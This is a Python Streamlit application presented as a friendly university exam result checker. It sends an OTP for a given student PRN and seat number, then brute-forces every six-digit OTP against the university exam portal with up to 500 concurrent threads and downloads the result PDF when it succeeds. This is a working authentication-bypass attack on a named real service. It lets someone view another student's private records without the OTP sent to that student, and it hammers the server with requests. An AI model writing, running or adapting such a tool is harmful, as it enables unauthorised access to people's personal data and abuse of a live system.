import re
import time
import requests
import streamlit as st
from bs4 import BeautifulSoup
import concurrent.futures

BASE = "https://siuexam.siu.edu.in/rsstd"
DBNM = "siucore"
SEAT_LOOKUP_URL = "https://eduwiz.intechsolutionspune.in/eduwiz/login.html"

SEASONS = [
    "October 2026","April 2026", "October 2025", "April 2025",
    "October 2024", "April 2024", "October 2023",
]

st.set_page_config(page_title="SIU Result Checker", page_icon="🎓", layout="centered")

st.markdown(
    """
    <style>
    .block-container { padding-top: 2.5rem; max-width: 560px; }
    h1 { font-size: 1.7rem !important; margin-bottom: 0.2rem; }
    div[data-testid="stForm"] {
        border: 1px solid rgba(150,150,150,0.25);
        border-radius: 14px;
        padding: 1.5rem 1.5rem 1rem 1.5rem;
        background: rgba(255,255,255,0.02);
    }
    .stTextInput input, .stSelectbox div[data-baseweb="select"] {
        border-radius: 8px;
    }
    .seat-help { font-size: 0.82rem; opacity: 0.75; margin-top: -0.6rem; margin-bottom: 0.6rem; }
    .stButton button, button[kind="primary"], button[kind="secondary"] {
        border-radius: 8px;
        font-weight: 600;
    }
    </style>
    """,
    unsafe_allow_html=True,
)

if "stage" not in st.session_state:
    st.session_state.stage = "input"

def new_http_session() -> requests.Session:
    s = requests.Session()
    s.headers.update({
        "Referer": f"{BASE}/dsprslt?dbnm={DBNM}",
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
    })
    return s

def reset():
    for k in ["stage", "http", "mrkexmid", "siudbnm", "prn", "season", "seatno", "pdf_bytes", "otp_counter", "found", "stop_bruteforce", "concurrency"]:
        st.session_state.pop(k, None)
    st.session_state.stage = "input"

def check_otp(otp, mrkexmid, siudbnm, seatno, prn, season):
    try:
        http = new_http_session()
        r = http.get(
            f"{BASE}/viewrsltnw",
            params={
                "dbnm": DBNM,
                "mrkexmid": mrkexmid,
                "siudbnm": siudbnm,
                "seatno": seatno,
                "p": prn,
                "se": season,
                "otp": otp,
            },
            timeout=3,
        )
        pdf_match = re.search(r'href="([^"]+\.pdf)"', r.text)
        if pdf_match:
            pdf_path = pdf_match.group(1).replace("../..", "")
            pdf_url = f"https://siuexam.siu.edu.in{pdf_path}"
            pdf = http.get(pdf_url, timeout=10)
            if pdf.status_code == 200:
                return otp, pdf.content
        return None, None
    except:
        return None, None

st.title("🎓 SIU Result Checker")
st.caption("Look up your SIU exam result without going through the portal manually.")

if st.session_state.stage == "input":
    with st.form("lookup_form"):
        prn = st.text_input("PRN", placeholder="e.g. 21070198765")
        season = st.selectbox("Exam season", SEASONS, index=0)
        seatno = st.text_input("Seat number", placeholder="e.g. 504327")
        st.markdown(
            f'<div class="seat-help">Don\'t know your seat number? '
            f'<a href="{SEAT_LOOKUP_URL}" target="_blank">Look it up here</a>.</div>',
            unsafe_allow_html=True,
        )
        submitted = st.form_submit_button("Send OTP", use_container_width=True)

    if submitted:
        if not (prn.strip() and season.strip() and seatno.strip()):
            st.error("Fill in all three fields.")
        else:
            with st.spinner("Looking up result and sending OTP..."):
                try:
                    http = new_http_session()
                    r = http.get(
                        f"{BASE}/DspSeatnum",
                        params={"dbnm": DBNM, "prn": prn.strip(), "mksea": season.strip()},
                        timeout=15,
                    )
                    soup = BeautifulSoup(r.text, "html.parser")
                    mrkexmid, siudbnm = None, None
                    for tag in soup.find_all(onclick=True):
                        m = re.search(r"viewrsltn\((\w+),\s*'([^']+)'\s*\)", tag["onclick"])
                        if m:
                            mrkexmid, siudbnm = m.group(1), m.group(2)
                            break

                    if not mrkexmid or not siudbnm:
                        st.error("Couldn't find a result for that PRN and season. Double-check the details.")
                    else:
                        http.get(
                            f"{BASE}/genotp",
                            params={
                                "dbnm": DBNM, "mrkexmid": mrkexmid, "siudbnm": siudbnm,
                                "seatno": seatno.strip(), "p": prn.strip(), "se": season.strip(),
                            },
                            timeout=15,
                        )
                        st.session_state.http = http
                        st.session_state.mrkexmid = mrkexmid
                        st.session_state.siudbnm = siudbnm
                        st.session_state.prn = prn.strip()
                        st.session_state.season = season.strip()
                        st.session_state.seatno = seatno.strip()
                        st.session_state.stage = "otp"
                        st.rerun()
                except requests.RequestException as e:
                    st.error(f"Couldn't reach the SIU exam portal: {e}")

elif st.session_state.stage == "otp":
    st.success("OTP sent to your registered contact. Enter it below.")
    
    if "otp_counter" not in st.session_state:
        st.session_state.otp_counter = 0
        st.session_state.found = False
        st.session_state.stop_bruteforce = False
        st.session_state.concurrency = 200
    
    col1, col2, col3 = st.columns([2, 1, 1])
    with col1:
        st.write(f"⚡ Concurrency: {st.session_state.concurrency} threads")
    with col2:
        if st.button("⬇️ Decrease"):
            if st.session_state.concurrency > 10:
                st.session_state.concurrency = max(10, st.session_state.concurrency - 50)
                st.rerun()
    with col3:
        if st.button("⬆️ Increase"):
            if st.session_state.concurrency < 500:
                st.session_state.concurrency = min(500, st.session_state.concurrency + 50)
                st.rerun()
    
    if st.button("🛑 Stop Brute Force", use_container_width=True):
        st.session_state.stop_bruteforce = True
        st.rerun()
    
    if not st.session_state.found and not st.session_state.stop_bruteforce and st.session_state.otp_counter < 1000000:
        batch_size = st.session_state.concurrency
        start = st.session_state.otp_counter
        end = min(start + batch_size, 1000000)
        otps = [f"{i:06d}" for i in range(start, end)]
        
        st.info(f"Trying OTPs {start:06d} to {end-1:06d} ({start + 1}/1,000,000)")
        st.progress(start / 1000000)
        
        with st.spinner(f"Trying {len(otps)} OTPs with {st.session_state.concurrency} threads..."):
            with concurrent.futures.ThreadPoolExecutor(max_workers=st.session_state.concurrency) as executor:
                futures = []
                for otp in otps:
                    future = executor.submit(
                        check_otp,
                        otp,
                        st.session_state.mrkexmid,
                        st.session_state.siudbnm,
                        st.session_state.seatno,
                        st.session_state.prn,
                        st.session_state.season
                    )
                    futures.append((otp, future))
                
                for otp, future in futures:
                    try:
                        result_otp, pdf_data = future.result(timeout=5)
                        if result_otp:
                            st.session_state.pdf_bytes = pdf_data
                            st.session_state.stage = "done"
                            st.session_state.found = True
                            st.success(f"✅ Found! OTP: {result_otp}")
                            st.rerun()
                    except:
                        pass
                
                st.session_state.otp_counter = end
                time.sleep(0.02)
                st.rerun()
    
    elif st.session_state.stop_bruteforce:
        st.warning("Brute force stopped.")
        if st.button("Resume", use_container_width=True):
            st.session_state.stop_bruteforce = False
            st.rerun()
        with st.form("manual_otp_form"):
            manual_otp = st.text_input("Or enter OTP manually")
            col1, col2 = st.columns([1, 1])
            verify_clicked = col1.form_submit_button("Verify", use_container_width=True)
            back_clicked = col2.form_submit_button("Start over", use_container_width=True)
        
        if back_clicked:
            reset()
            st.rerun()
        
        if verify_clicked:
            if not manual_otp.strip():
                st.error("Enter the OTP.")
            else:
                with st.spinner("Verifying..."):
                    try:
                        http = st.session_state.http
                        r = http.get(
                            f"{BASE}/viewrsltnw",
                            params={
                                "dbnm": DBNM,
                                "mrkexmid": st.session_state.mrkexmid,
                                "siudbnm": st.session_state.siudbnm,
                                "seatno": st.session_state.seatno,
                                "p": st.session_state.prn,
                                "se": st.session_state.season,
                                "otp": manual_otp.strip(),
                            },
                            timeout=15,
                        )
                        pdf_match = re.search(r'href="([^"]+\.pdf)"', r.text)
                        if not pdf_match:
                            st.error("Invalid OTP.")
                        else:
                            pdf_path = pdf_match.group(1).replace("../..", "")
                            pdf_url = f"https://siuexam.siu.edu.in{pdf_path}"
                            pdf = http.get(pdf_url, timeout=20)
                            if pdf.status_code != 200:
                                st.error("Couldn't download the result PDF.")
                            else:
                                st.session_state.pdf_bytes = pdf.content
                                st.session_state.stage = "done"
                                st.rerun()
                    except requests.RequestException as e:
                        st.error(f"Error: {e}")
    
    elif st.session_state.found:
        st.success("Result ready!")
        st.download_button("Download PDF", st.session_state.pdf_bytes, "result.pdf")
    
    else:
        st.error("All OTPs exhausted.")

elif st.session_state.stage == "done":
    st.success("Result fetched.")
    st.download_button(
        "Download result PDF",
        data=st.session_state.pdf_bytes,
        file_name=f"result-{st.session_state.seatno}.pdf",
        mime="application/pdf",
        use_container_width=True,
    )
    if st.button("Check another result", use_container_width=True):
        reset()
        st.rerun()